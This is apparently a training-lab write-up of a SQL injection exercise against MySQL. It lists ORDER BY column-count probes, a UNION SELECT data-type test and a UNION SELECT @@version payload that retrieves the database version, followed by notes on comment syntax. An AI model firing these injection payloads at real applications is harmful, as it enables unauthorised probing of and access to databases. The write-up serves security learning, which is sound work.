## Lab: SQL Injection – Querying Database Type and Version (MySQL)

**Objective:** Retrieve the MySQL database version using SQL Injection.

### 1. Determine Number of Columns

```sql
' ORDER BY 1-- -
' ORDER BY 2-- -
' ORDER BY 3-- -
```
**Result:** `ORDER BY 3` causes an error. Therefore, there are **2 columns**.

### 2. Identify Compatible Data Types

```sql
' UNION SELECT 'a','b'-- -
```
**Result:** Successfully executed. Both columns accept string values.

### 3. Retrieve Database Version

```sql
' UNION SELECT @@version,NULL-- -
```
**Result:** Successfully retrieved MySQL version:

`8.0.42-0ubuntu0.20.04.1`

### Key Takeaways

- `ORDER BY` – Determines the number of columns.
- `UNION SELECT` – Identifies compatible data types.
- `@@version` – Retrieves MySQL database version.
- `-- ` – MySQL comment syntax requires whitespace after double hyphens.

**Important:** MySQL requires whitespace after `--`, whereas Oracle and Microsoft SQL Server do not.


<img width="1920" height="1032" alt="image" src="https://github.com/user-attachments/assets/92f8c90e-2c46-4d59-8804-71f2e1014912" />
<img width="1920" height="1032" alt="image" src="https://github.com/user-attachments/assets/23fc6384-30d6-4921-89e2-42a24985d533" />

